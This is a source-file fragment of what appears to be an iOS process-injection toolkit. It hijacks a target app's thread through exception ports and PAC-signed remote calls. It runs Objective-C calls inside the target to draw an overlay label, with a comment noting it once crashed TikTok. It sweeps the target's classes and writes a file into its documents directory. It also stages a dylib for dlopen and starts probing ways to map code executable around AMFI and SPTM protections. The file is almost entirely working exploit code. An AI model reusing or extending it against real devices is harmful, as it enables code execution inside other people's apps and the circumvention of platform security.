    if (ok && result) *result = out;
    return ok;
}

static BOOL RCDuoOverlayProbe(
    RCDuoPACSigner *signer, uint64_t targetThread,
    uint64_t targetOriginalOptions, mach_port_t exceptionPort,
    RCDuoExceptionMessage *pending, BOOL *pendingActive,
    uint64_t setjmpFn, uint64_t mallocFn,
    krw_log_block_t logger, NSError **error) {
    uint64_t msgSend = 0;
    if (!RCDuoResolveRemoteSymbol("objc_msgSend", &msgSend, error) || !msgSend)
        return NO;
    uint64_t scratch = 0;
    if (!RCDuoCallRemote(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, mallocFn, 0x400, 0, 0, 0,
            &scratch, logger, error, @"overlay-scratch")) return NO;
    scratch &= kDuoUserVAMask;
    if (!scratch) {
        if (error) *error = RCError(300, @"overlay scratch malloc returned null");
        return NO;
    }
    RCLog(logger, @"RC DUO OVERLAY step=scratch addr=0x%016llx",
          (unsigned long long)scratch);
    static const struct { uint64_t off; const char *text; size_t len; } strings[] = {
        { 0x00, "MirsaLiveEdit", 14 },
        { 0x20, "frame", 6 },
        { 0x30, "UIFontTextStyleHeadline", 24 },
        { 0x60, "{CGRect={CGPoint=dd}{CGSize=dd}}", 33 },
    };
    for (size_t i = 0; i < sizeof(strings) / sizeof(strings[0]); ++i) {
        if (!RCDuoRemoteSpill(signer, targetThread, targetOriginalOptions,
                exceptionPort, pending, pendingActive, scratch + strings[i].off,
                (const uint8_t *)strings[i].text, strings[i].len,
                setjmpFn, logger, error)) {
            RCLog(logger, @"RC DUO OVERLAY step=spill_string failed off=0x%llx",
                  (unsigned long long)strings[i].off);
            return NO;
        }
    }
    double rect[4] = { 20.0, 140.0, 350.0, 60.0 };
    if (!RCDuoRemoteSpill(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, scratch + 0x100,
            (const uint8_t *)rect, sizeof(rect), setjmpFn, logger, error)) {
        RCLog(logger, @"RC DUO OVERLAY step=spill_rect failed");
        return NO;
    }
    uint64_t UIApplication = RCDuoClass(signer, "UIApplication");
    uint64_t UILabel       = RCDuoClass(signer, "UILabel");
    uint64_t NSValue       = RCDuoClass(signer, "NSValue");
    uint64_t UIFont        = RCDuoClass(signer, "UIFont");
    uint64_t NSString      = RCDuoClass(signer, "NSString");
    uint64_t UIColor       = RCDuoClass(signer, "UIColor");
    if (!UIApplication || !UILabel || !NSValue || !UIFont || !NSString || !UIColor) {
        if (error) *error = RCError(301, @"overlay class translation failed");
        return NO;
    }
    uint64_t app = 0, windows = 0, win = 0, lbl = 0;
    uint64_t labelStr = 0, font = 0, color = 0, value = 0, keyStr = 0;
    uint64_t headlineStr = 0, dummy = 0;
    if (!RCDuoOverlayCall(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, msgSend, UIApplication,
            "sharedApplication", 0, 0, 0, &app, logger, error, @"ov-app")) return NO;
    if (!RCDuoOverlayCall(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, msgSend, app,
            "windows", 0, 0, 0, &windows, logger, error, @"ov-windows")) return NO;
    if (!RCDuoOverlayCall(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, msgSend, windows,
            "firstObject", 0, 0, 0, &win, logger, error, @"ov-win")) return NO;
    if (!RCDuoOverlayCall(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, msgSend, UILabel,
            "new", 0, 0, 0, &lbl, logger, error, @"ov-label")) return NO;
    if (!app || !windows || !win || !lbl) {
        if (error) *error = RCError(302, @"overlay app/window/label was nil");
        return NO;
    }
    if (!RCDuoOverlayCall(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, msgSend, NSString,
            "stringWithUTF8String:", 1, scratch + 0x00, 0, &labelStr,
            logger, error, @"ov-text-string")) return NO;
    if (!RCDuoOverlayCall(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, msgSend, lbl,
            "setText:", 1, labelStr, 0, &dummy, logger, error, @"ov-set-text")) return NO;
    if (!RCDuoOverlayCall(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, msgSend, UIColor,
            "labelColor", 0, 0, 0, &color, logger, error, @"ov-color")) return NO;
    if (!RCDuoOverlayCall(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, msgSend, lbl,
            "setTextColor:", 1, color, 0, &dummy, logger, error, @"ov-set-color")) return NO;
    if (!RCDuoOverlayCall(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, msgSend, NSString,
            "stringWithUTF8String:", 1, scratch + 0x30, 0, &headlineStr,
            logger, error, @"ov-headline-string")) return NO;
    if (!RCDuoOverlayCall(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, msgSend, UIFont,
            "preferredFontForTextStyle:", 1, headlineStr, 0, &font,
            logger, error, @"ov-font")) return NO;
    if (!RCDuoOverlayCall(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, msgSend, lbl,
            "setFont:", 1, font, 0, &dummy, logger, error, @"ov-set-font")) return NO;
    if (!RCDuoOverlayCall(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, msgSend, NSValue,
            "valueWithBytes:objCType:", 2, scratch + 0x100, scratch + 0x60,
            &value, logger, error, @"ov-value")) return NO;
    if (!RCDuoOverlayCall(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, msgSend, NSString,
            "stringWithUTF8String:", 1, scratch + 0x20, 0, &keyStr,
            logger, error, @"ov-key-string")) return NO;
    if (!RCDuoOverlayCall(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, msgSend, lbl,
            "setValue:forKey:", 2, value, keyStr, &dummy,
            logger, error, @"ov-set-frame")) return NO;
    /* View-hierarchy mutations must run on the main thread: calling
     * -addSubview: from the hijacked timer thread killed TikTok. Hop to the
     * main thread's run loop with performSelector:onThread:withObject:waitUntilDone:. */
    uint64_t NSThreadCls = RCDuoClass(signer, "NSThread");
    uint64_t threadMain = 0, dummy2 = 0;
    if (!NSThreadCls) {
        if (error) *error = RCError(301, @"NSThread translation failed");
        return NO;
    }
    if (!RCDuoOverlayCall(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, msgSend, NSThreadCls,
            "mainThread", 0, 0, 0, &threadMain, logger, error,
            @"ov-main-thread")) return NO;
    uint64_t selRegisterNameFn = 0;
    if (!RCDuoResolveRemoteSymbol("sel_registerName", &selRegisterNameFn, error) ||
        !selRegisterNameFn) return NO;
    static const char *selNames[3] = {
        "addSubview:", "bringSubviewToFront:", "setNeedsDisplay"
    };
    uint64_t selValues[3] = { 0, 0, 0 };
    for (int si = 0; si < 3; ++si) {
        uint64_t nameAt = scratch + 0x120 + (uint64_t)si * 0x20;
        if (!RCDuoRemoteSpill(signer, targetThread, targetOriginalOptions,
                exceptionPort, pending, pendingActive, nameAt,
                (const uint8_t *)selNames[si], strlen(selNames[si]) + 1,
                setjmpFn, logger, error)) return NO;
        if (!RCDuoCallRemote(signer, targetThread, targetOriginalOptions,
                exceptionPort, pending, pendingActive, selRegisterNameFn,
                nameAt, 0, 0, 0, &selValues[si], logger, error,
                @"ov-sel-register")) return NO;
        RCLog(logger, @"RC DUO OVERLAY call=ov-sel-register idx=%d sel=%s ok=1 ret=0x%016llx",
              si, selNames[si], (unsigned long long)selValues[si]);
    }
    if (!RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, msgSend, win,
            "performSelector:onThread:withObject:waitUntilDone:", 4,
            selValues[0], threadMain, lbl, 1, &dummy2, logger, error)) return NO;
    RCLog(logger, @"RC DUO OVERLAY call=ov-add sel=addSubview: ok=1");
    if (!RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, msgSend, win,
            "performSelector:onThread:withObject:waitUntilDone:", 4,
            selValues[1], threadMain, lbl, 1, &dummy2, logger, error)) return NO;
    RCLog(logger, @"RC DUO OVERLAY call=ov-front sel=bringSubviewToFront: ok=1");
    if (!RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, msgSend, lbl,
            "performSelector:onThread:withObject:waitUntilDone:", 4,
            selValues[2], threadMain, 0, 1, &dummy2, logger, error)) return NO;
    RCLog(logger, @"RC DUO OVERLAY call=ov-needs-display sel=setNeedsDisplay ok=1");
    RCLog(logger, @"RC DUO OVERLAY step=done win=0x%016llx label=0x%016llx",
          (unsigned long long)win, (unsigned long long)lbl);
    return YES;
}

static BOOL RCDuoSweepProbe(
    RCDuoPACSigner *signer, uint64_t targetThread,
    uint64_t targetOriginalOptions, mach_port_t exceptionPort,
    RCDuoExceptionMessage *pending, BOOL *pendingActive,
    uint64_t setjmpFn, uint64_t mallocFn,
    krw_log_block_t logger, NSError **error) {
    uint64_t msgSend = 0;
    if (!RCDuoResolveRemoteSymbol("objc_msgSend", &msgSend, error) || !msgSend)
        return NO;
    uint64_t scratch = 0;
    if (!RCDuoCallRemote(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, mallocFn, 0x800, 0, 0, 0,
            &scratch, logger, error, @"sweep-malloc")) return NO;
    scratch &= kDuoUserVAMask;
    if (!scratch) {
        if (error) *error = RCError(310, @"sweep scratch malloc returned null");
        return NO;
    }
    static const char *classNames[] = {
        "UIApplication", "UIWindow", "UIView", "UILabel", "UITextField",
        "UITextView", "UISlider", "UIButton", "UIPanGestureRecognizer",
        "UILongPressGestureRecognizer", "UIAlertController", "NSThread",
        "NSRunLoop", "NSValue", "NSMutableDictionary", "NSJSONSerialization",
        "NSFileManager"
    };
    enum { kSweepClassCount = sizeof(classNames) / sizeof(classNames[0]) };
    static const char *selNames[] = {
        "isMainThread", "mainThread", "subviews", "count", "objectAtIndex:",
        "dataWithJSONObject:options:error:", "writeToFile:atomically:",
        "fileExistsAtPath:", "dictionary", "setObject:forKey:",
        "performSelectorOnMainThread:withObject:waitUntilDone:",
        "setText:", "setFont:", "setTextColor:", "frame", "setFrame:"
    };
    enum { kSweepSelCount = sizeof(selNames) / sizeof(selNames[0]) };
    const uint64_t selBase = scratch + 0x220;
    for (size_t i = 0; i < kSweepClassCount; ++i) {
        if (!RCDuoRemoteSpill(signer, targetThread, targetOriginalOptions,
                exceptionPort, pending, pendingActive, scratch + i * 0x20,
                (const uint8_t *)classNames[i], strlen(classNames[i]) + 1,
                setjmpFn, logger, error)) return NO;
    }
    for (size_t i = 0; i < kSweepSelCount; ++i) {
        if (!RCDuoRemoteSpill(signer, targetThread, targetOriginalOptions,
                exceptionPort, pending, pendingActive, selBase + i * 0x40,
                (const uint8_t *)selNames[i], strlen(selNames[i]) + 1,
                setjmpFn, logger, error)) return NO;
    }
    uint64_t classes[kSweepClassCount];
    for (size_t i = 0; i < kSweepClassCount; ++i) {
        classes[i] = RCDuoClass(signer, classNames[i]);
        RCLog(logger, @"RC DUO SWEEP class=%s addr=0x%016llx",
              classNames[i], (unsigned long long)classes[i]);
    }
    uint64_t selRegisterFn = 0;
    if (!RCDuoResolveRemoteSymbol("sel_registerName", &selRegisterFn, error) ||
        !selRegisterFn) return NO;
    uint64_t sels[kSweepSelCount];
    for (size_t i = 0; i < kSweepSelCount; ++i) {
        uint64_t sel = 0;
        if (!RCDuoCallRemote(signer, targetThread, targetOriginalOptions,
                exceptionPort, pending, pendingActive, selRegisterFn,
                selBase + i * 0x40, 0, 0, 0, &sel, logger, error,
                @"sweep-sel-register")) return NO;
        sels[i] = sel;
        RCLog(logger, @"RC DUO SWEEP sel=%s address=0x%016llx",
              selNames[i], (unsigned long long)sel);
    }
    uint64_t classGetInstanceMethodFn = 0, classGetClassMethodFn = 0;
    (void)RCDuoResolveRemoteSymbol("class_getInstanceMethod",
                                   &classGetInstanceMethodFn, NULL);
    (void)RCDuoResolveRemoteSymbol("class_getClassMethod",
                                   &classGetClassMethodFn, NULL);
    static const struct { int cls; int sel; BOOL classMethod; } pairs[] = {
        { 3, 11, NO }, { 3, 12, NO }, { 3, 13, NO }, { 3, 14, NO },
        { 3, 15, NO }, { 4, 11, NO }, { 1, 2, NO }, { 1, 2, NO },
        { 11, 0, YES }, { 11, 1, YES }, { 11, 10, NO },
        { 15, 5, YES }, { 14, 8, YES }, { 14, 9, NO },
        { 16, 7, NO }, { 16, 6, NO },
    };
    if (classGetInstanceMethodFn) {
        for (size_t i = 0; i < sizeof(pairs) / sizeof(pairs[0]); ++i) {
            if (pairs[i].classMethod) continue;
            uint64_t method = 0;
            if (!RCDuoCallRemote(signer, targetThread, targetOriginalOptions,
                    exceptionPort, pending, pendingActive,
                    classGetInstanceMethodFn, classes[pairs[i].cls],
                    sels[pairs[i].sel], 0, 0, &method, logger, error,
                    @"sweep-gim")) return NO;
            RCLog(logger, @"RC DUO SWEEP instance cls=%s sel=%s found=%d",
                  classNames[pairs[i].cls], selNames[pairs[i].sel],
                  method != 0);
        }
    }
    if (classGetClassMethodFn) {
        for (size_t i = 0; i < sizeof(pairs) / sizeof(pairs[0]); ++i) {
            if (!pairs[i].classMethod) continue;
            uint64_t method = 0;
            if (!RCDuoCallRemote(signer, targetThread, targetOriginalOptions,
                    exceptionPort, pending, pendingActive,
                    classGetClassMethodFn, classes[pairs[i].cls],
                    sels[pairs[i].sel], 0, 0, &method, logger, error,
                    @"sweep-gcm")) return NO;
            RCLog(logger, @"RC DUO SWEEP classmethod cls=%s sel=%s found=%d",
                  classNames[pairs[i].cls], selNames[pairs[i].sel],
                  method != 0);
        }
    }
    uint64_t isMain = 0, threadMain = 0;
    if (!RCDuoOverlayCall(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, msgSend, classes[11],
            "isMainThread", 0, 0, 0, &isMain, logger, error,
            @"sweep-isMainThread")) return NO;
    RCLog(logger, @"RC DUO SWEEP isMainThread_on_target_thread=%llu",
          (unsigned long long)(isMain & 0xff));
    if (!RCDuoOverlayCall(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, msgSend, classes[11],
            "mainThread", 0, 0, 0, &threadMain, logger, error,
            @"sweep-mainThread")) return NO;
    uint64_t app = 0, windowsArr = 0, win = 0, subviews = 0, subCount = 0;
    if (!RCDuoOverlayCall(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, msgSend, classes[0],
            "sharedApplication", 0, 0, 0, &app, logger, error,
            @"sweep-app")) return NO;
    if (!RCDuoOverlayCall(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, msgSend, app,
            "windows", 0, 0, 0, &windowsArr, logger, error,
            @"sweep-windows")) return NO;
    if (!RCDuoOverlayCall(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, msgSend, windowsArr,
            "firstObject", 0, 0, 0, &win, logger, error,
            @"sweep-window")) return NO;
    if (!RCDuoOverlayCall(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, msgSend, win,
            "subviews", 0, 0, 0, &subviews, logger, error,
            @"sweep-subviews")) return NO;
    if (!RCDuoOverlayCall(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, msgSend, subviews,
            "count", 0, 0, 0, &subCount, logger, error,
            @"sweep-subviews-count")) return NO;
    RCLog(logger, @"RC DUO SWEEP win=0x%016llx subviews=0x%016llx count=%llu",
          (unsigned long long)win, (unsigned long long)subviews,
          (unsigned long long)subCount);
    uint64_t nsSearchFn = 0;
    if (RCDuoResolveRemoteSymbol("NSSearchPathForDirectoriesInDomains",
                                 &nsSearchFn, NULL) && nsSearchFn) {
        uint64_t dirs = 0, docsDir = 0;
        if (RCDuoCallRemote(signer, targetThread, targetOriginalOptions,
                exceptionPort, pending, pendingActive, nsSearchFn, 9, 1, 1,
                0, &dirs, logger, error, @"sweep-docs")) {
            uint64_t dirsArr = dirs & kDuoUserVAMask;
            if (dirsArr &&
                RCDuoOverlayCall(signer, targetThread, targetOriginalOptions,
                    exceptionPort, pending, pendingActive, msgSend, dirsArr,
                    "firstObject", 0, 0, 0, &docsDir, logger, error,
                    @"sweep-docs-first")) {
                RCLog(logger, @"RC DUO SWEEP docs_dir=0x%016llx",
                      (unsigned long long)docsDir);
                uint64_t dict = 0, valStr = 0, data = 0, wr = 0;
                uint64_t dummy = 0;
                (void)RCDuoOverlayCall(signer, targetThread,
                    targetOriginalOptions, exceptionPort, pending,
                    pendingActive, msgSend, classes[14], "dictionary",
                    0, 0, 0, &dict, logger, error, @"sweep-dict");
                uint64_t NSStringCls = RCDuoClass(signer, "NSString");
                if (dict && NSStringCls) {
                    RCDuoOverlayCall(signer, targetThread, targetOriginalOptions,
                        exceptionPort, pending, pendingActive, msgSend,
                        NSStringCls, "stringWithUTF8String:", 1,
                        selBase, 0, &valStr, logger, error, @"sweep-valstr");
                    RCDuoOverlayCall(signer, targetThread, targetOriginalOptions,
                        exceptionPort, pending, pendingActive, msgSend,
                        dict, "setObject:forKey:", 2, valStr, valStr, &dummy,
                        logger, error, @"sweep-dict-set");
                    if (!RCDuoRemoteMessage(signer, targetThread,
                            targetOriginalOptions, exceptionPort, pending,
                            pendingActive, msgSend, classes[15],
                            "dataWithJSONObject:options:error:", 3, dict, 0,
                            0, 0, &data, logger, error)) {
                        RCLog(logger, @"RC DUO SWEEP json_data=FAIL");
                    } else {
                        RCLog(logger, @"RC DUO SWEEP json_data=0x%016llx",
                              (unsigned long long)data);
                        if (!RCDuoRemoteMessage(signer, targetThread,
                                targetOriginalOptions, exceptionPort, pending,
                                pendingActive, msgSend, data,
                                "writeToFile:atomically:", 2, docsDir, 1, 0, 0,
                                &wr, logger, error)) {
                            RCLog(logger, @"RC DUO SWEEP write_json=FAIL");
                        } else {
                            RCLog(logger, @"RC DUO SWEEP write_json=%llu",
                                  (unsigned long long)(wr & 0xff));
                        }
                    }
                }
            }
        }
    } else {
        RCLog(logger, @"RC DUO SWEEP docs_dir=SKIP (symbol not found)");
    }
    RCLog(logger, @"RC DUO SWEEP step=done");
    return YES;
}

static BOOL RCDuoInjectDylibBodyLocal(
    RCDuoPACSigner *signer, uint64_t targetThread,
    uint64_t targetOriginalOptions, mach_port_t exceptionPort,
    RCDuoExceptionMessage *pending, BOOL *pendingActive,
    uint64_t targetProc, pid_t targetPID,
    const uint8_t *payload, size_t payloadSize,
    krw_log_block_t logger, NSError **error) {
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    NSError *operationError = nil, *sessionError = nil;
    NSError *macEnforceError = nil;
    BOOL success = NO, csflagsPatched = NO, readOK = NO, sessionEnded = NO;
    uint64_t ro = 0, rawRo = 0, originalQword = 0, readbackQword = 0;
    uint64_t csflagsPA = 0, csflagsAlias = 0;
    uint32_t originalFlags = 0, patchedFlags = 0;
    uint64_t setjmpFn = 0, mallocFn = 0, getenvFn = 0, strlenFn = 0;
    uint64_t dlopenFn = 0, dlerrorFn = 0, csopsFn = 0;
    uint64_t ptraceFn = 0, syscallFn = 0, getppidFn = 0, errnoFn = 0;
    uint64_t mmapFn = 0, mprotectFn = 0;
    uint64_t scratch = 0, pathBuffer = 0, envPtr = 0, callResult = 0;
    uint64_t handle = 0, envLength = 0, envLength2 = 0;
    char envBuf[320] = {0};
    char pathBuf[512] = {0};
    char teamID[80] = {0};
    char sourceTeamID[80] = {0};
    uint8_t *patchedPayload = NULL;
    const uint8_t *stagePayload = payload;
    size_t stagePayloadSize = payloadSize;
    BOOL macEnforceCleared = NO;
    uint64_t macEnforceSlot = 0, macEnforceOriginal = 0;
    uint8_t table[0x20];
    uint8_t procBefore[0x800], procAfter[0x800];
    memset(table, 0, sizeof(table));
    memset(procBefore, 0, sizeof(procBefore));
    memset(procAfter, 0, sizeof(procAfter));

    if (!RCDuoResolveRemoteSymbol("malloc", &mallocFn, &operationError) ||
        !RCDuoResolveRemoteSymbol("getenv", &getenvFn, &operationError) ||
        !RCDuoResolveRemoteSymbol("strlen", &strlenFn, &operationError) ||
        !RCDuoResolveRemoteSymbol("dlopen", &dlopenFn, &operationError) ||
        !RCDuoResolveRemoteSymbol("dlerror", &dlerrorFn, &operationError) ||
        !RCDuoResolveRemoteSymbol("csops", &csopsFn, &operationError)) {
        goto cleanup;
    }
    (void)RCDuoResolveRemoteSymbol("ptrace", &ptraceFn, NULL);
    (void)RCDuoResolveRemoteSymbol("syscall", &syscallFn, NULL);
    (void)RCDuoResolveRemoteSymbol("getppid", &getppidFn, NULL);
    (void)RCDuoResolveRemoteSymbol("__error", &errnoFn, NULL);
    (void)RCDuoResolveRemoteSymbol("mmap", &mmapFn, NULL);
    (void)RCDuoResolveRemoteSymbol("mprotect", &mprotectFn, NULL);
    if (!ptraceFn && !syscallFn) {
        operationError = RCError(280,
            @"neither ptrace nor syscall was available in the target");
        goto cleanup;
    }
    if (!RCDuoResolveRemoteSymbol("setjmp", &setjmpFn, NULL)) {
        if (!RCDuoResolveRemoteSymbol("_setjmp", &setjmpFn,
                                      &operationError)) goto cleanup;
    }
    memcpy(table + 0x10, "TMPDIR", 7);
    if (!RCDuoCallRemote(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, mallocFn,
            0x400, 0, 0, 0, &scratch, logger, &operationError,
            @"local-malloc-scratch")) goto cleanup;
    scratch &= kDuoUserVAMask;
    if (!scratch) {
        operationError = RCError(260,
            @"target malloc returned null for local staging scratch");
        goto cleanup;
    }
    if (!RCDuoRemoteSpill(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, scratch, table,
            sizeof(table), setjmpFn, logger, &operationError)) goto cleanup;
    /* Query the target's code-signing identity through its own csops before
     * touching it.  CS_OPS_TEAMID(14) returns an 8-byte big-endian header
     * followed by the NUL-terminated Team ID; CS_OPS_STATUS(0) and
     * CS_OPS_VALIDATION_CATEGORY(17) are 32-bit words. */
    {
        uint64_t statusBuf = scratch + 0x100;
        uint64_t catBuf = scratch + 0x110;
        uint64_t teamBuf = scratch + 0x120;
        uint8_t statusBytes[8] = {0};
        uint8_t catBytes[8] = {0};
        uint8_t teamBytes[32] = {0};
        uint64_t statusRet = 0, catRet = 0, teamRet = 0;
        BOOL statusOK = RCDuoCallRemote(signer, targetThread,
                targetOriginalOptions, exceptionPort, pending, pendingActive,
                csopsFn, (uint64_t)(uint32_t)targetPID, 0, statusBuf, 4,
                &statusRet, logger, &operationError, @"local-csops-status") &&
            RCDuoReadTargetMemoryViaAperture(targetProc, statusBuf,
                statusBytes, 4, logger, NULL);
        BOOL catOK = RCDuoCallRemote(signer, targetThread,
                targetOriginalOptions, exceptionPort, pending, pendingActive,
                csopsFn, (uint64_t)(uint32_t)targetPID, 17, catBuf, 4,
                &catRet, logger, &operationError,
                @"local-csops-validation-category") &&
            RCDuoReadTargetMemoryViaAperture(targetProc, catBuf,
                catBytes, 4, logger, NULL);
        BOOL teamOK = RCDuoCallRemote(signer, targetThread,
                targetOriginalOptions, exceptionPort, pending, pendingActive,
                csopsFn, (uint64_t)(uint32_t)targetPID, 14, teamBuf, 64,
                &teamRet, logger, &operationError, @"local-csops-teamid") &&
            RCDuoReadTargetMemoryViaAperture(targetProc, teamBuf,
                teamBytes, 32, logger, NULL);
        uint32_t statusVal = statusOK ? RCDuoLE32(statusBytes) : 0;
        uint32_t catVal = catOK ? RCDuoLE32(catBytes) : 0xff;
        RCLog(logger,
              @"RC DUO INJECT csops status_ok=%d ret=0x%llx flags=0x%08x cat_ok=%d ret=0x%llx category=%u team_ok=%d ret=0x%llx",
              statusOK, (unsigned long long)statusRet, statusVal,
              catOK, (unsigned long long)catRet, catVal,
              teamOK, (unsigned long long)teamRet);
        if (!teamOK) {
            if (!operationError) operationError = RCError(281,
                @"target csops(CS_OPS_TEAMID) failed");
            goto cleanup;
        }
        teamBytes[sizeof(teamBytes) - 1] = 0;
        size_t idLen = strnlen((const char *)teamBytes + 8,
                               sizeof(teamBytes) - 8);
        if (idLen == 0 || idLen >= sizeof(teamID)) {
            operationError = RCError(281,
                @"target Team ID was empty or too long");
            goto cleanup;
        }
        memcpy(teamID, teamBytes + 8, idLen);
        teamID[idLen] = 0;
        RCLog(logger, @"RC DUO INJECT target team=%@ category=%u flags=0x%08x",
              [NSString stringWithUTF8String:teamID] ?: @"<bad>",
              catVal, statusVal);
        RCDuoReadDylibTeamID(payload, payloadSize, sourceTeamID,
                             sizeof(sourceTeamID), logger);
        RCLog(logger,
              @"RC DUO INJECT source_team=%@ target_team=%@ patch=skipped",
              [NSString stringWithUTF8String:sourceTeamID] ?: @"<none>",
              [NSString stringWithUTF8String:teamID] ?: @"<bad>");
        stagePayload = payload;
        stagePayloadSize = payloadSize;
    }
    if (!RCDuoCallRemote(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, getenvFn,
            scratch + 0x10, 0, 0, 0, &envPtr, logger, &operationError,
            @"local-getenv-tmpdir")) goto cleanup;
    envPtr &= kDuoUserVAMask;
    if (!envPtr) {
        operationError = RCError(261,
            @"target getenv(TMPDIR) returned null");
        goto cleanup;
    }
    if (!RCDuoCallRemote(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, strlenFn,
            envPtr, 0, 0, 0, &envLength, logger, &operationError,
            @"local-strlen-tmpdir")) goto cleanup;
    if (envLength < 2 || envLength >= sizeof(envBuf) - 32) {
        operationError = RCError(262, [NSString stringWithFormat:
            @"target TMPDIR length was invalid: %llu",
            (unsigned long long)envLength]);
        goto cleanup;
    }
    memset(envBuf, 0, sizeof(envBuf));
    if (!RCDuoReadTargetMemoryViaAperture(targetProc, envPtr, envBuf,
            (size_t)envLength + 1, logger, &operationError)) goto cleanup;
    envBuf[sizeof(envBuf) - 1] = '\0';
    envLength2 = strlen(envBuf);
    if (envLength2 < 2 || envLength2 != envLength) {
        operationError = RCError(263, [NSString stringWithFormat:
            @"target TMPDIR read mismatch len=%zu expected=%llu value=%s",
            envLength2, (unsigned long long)envLength, envBuf]);
        goto cleanup;
    }
    /* Unique per-run name: a stale file with the old fixed name (possibly
     * owned by another uid or mode 0400) makes O_CREAT|O_TRUNC fail with
     * EACCES even inside the writable container. */
    char stageName[64] = {0};
    snprintf(stageName, sizeof(stageName), "mirsa_le_%d_%llu.dylib",
             (int)targetPID,
             (unsigned long long)(mach_absolute_time() & 0xffffffULL));
    snprintf(pathBuf, sizeof(pathBuf), "%s%s%s", envBuf,
             envBuf[envLength2 - 1] == '/' ? "" : "/", stageName);
    RCLog(logger,
          @"RC DUO INJECT local_stage path=%s target_pid=%d bytes=%zu mode=orig tmpdir=%@",
          pathBuf, targetPID, stagePayloadSize,
          [NSString stringWithUTF8String:envBuf] ?: @"<non-utf8>");
    struct stat dirSt;
    memset(&dirSt, 0, sizeof(dirSt));
    if (stat(envBuf, &dirSt) == 0) {
        RCLog(logger,
              @"RC DUO INJECT local_stage dir_stat ok=1 uid=%u gid=%u mode=0%o",
              (unsigned)dirSt.st_uid, (unsigned)dirSt.st_gid,
              (unsigned)(dirSt.st_mode & 07777));
    } else {
        RCLog(logger,
              @"RC DUO INJECT local_stage dir_stat ok=0 errno=%d",
              errno);
    }
    if (!RCDuoStageLocalFile(pathBuf, stagePayload, stagePayloadSize,
            logger, &operationError)) goto cleanup;

    if (!RCDuoCallRemote(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, mallocFn,
            0x400, 0, 0, 0, &pathBuffer, logger, &operationError,
            @"local-malloc-path")) goto cleanup;
    pathBuffer &= kDuoUserVAMask;
    if (!pathBuffer) {
        operationError = RCError(265,
            @"target malloc returned null for local dylib path");
        goto cleanup;
    }
    if (!RCDuoRemoteSpill(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, pathBuffer,
            (const uint8_t *)(uintptr_t)pathBuf, strlen(pathBuf) + 1,
            setjmpFn, logger, &operationError)) goto cleanup;

    /* RemoteCall overlay probe (step 1 of the tweak path).  Stop after the
     * probe: the TXM file-mapping path below is known to be blocked by the
     * SPTM-protected TXMAddressSpace page and would only crash the device. */
    {
        NSError *overlayError = nil;
        BOOL overlayPassed = RCDuoOverlayProbe(signer, targetThread,
            targetOriginalOptions, exceptionPort, pending, pendingActive,
            setjmpFn, mallocFn, logger, &overlayError);
        if (overlayPassed) {
            RCLog(logger, @"RC DUO OVERLAY probe=PASS");
            NSError *sweepError = nil;
            if (RCDuoSweepProbe(signer, targetThread, targetOriginalOptions,
                    exceptionPort, pending, pendingActive, setjmpFn,
                    mallocFn, logger, &sweepError)) {
                RCLog(logger, @"RC DUO SWEEP probe=PASS");
            } else {
                RCLog(logger, @"RC DUO SWEEP probe=FAIL error=%@",
                      sweepError.localizedDescription ?: @"unknown");
            }
            success = YES;
            goto cleanup;
        }
        RCLog(logger, @"RC DUO OVERLAY probe=FAIL error=%@",
              overlayError.localizedDescription ?: @"unknown");
        operationError = overlayError ?: RCError(303,
            @"overlay probe failed");
        goto cleanup;
    }

    /* Probe whether a validly-signed file (the staged dylib) can be mapped
     * executable via mach_vm_remap_new(copy=TRUE) without AMFI's LV mmap hook.
     * We execute a plain `ret` that exists inside __TEXT,__text at 0x4120. */
    BOOL fileExecOK = NO;
    {
        uint64_t remapFn = 0, taskSelfSym = 0, openFn = 0, fcntlFn = 0;
        uint64_t machVmProtectFn = 0;
        (void)RCDuoResolveRemoteSymbol("mach_vm_protect", &machVmProtectFn, NULL);
        if (!machVmProtectFn)
            (void)RCDuoResolveRemoteSymbol("_kernelrpc_mach_vm_protect_trap",
                                           &machVmProtectFn, NULL);
        (void)RCDuoResolveRemoteSymbol("mach_vm_remap_new", &remapFn, NULL);
        if (!remapFn)
            (void)RCDuoResolveRemoteSymbol("_kernelrpc_mach_vm_remap_new",
                                           &remapFn, NULL);
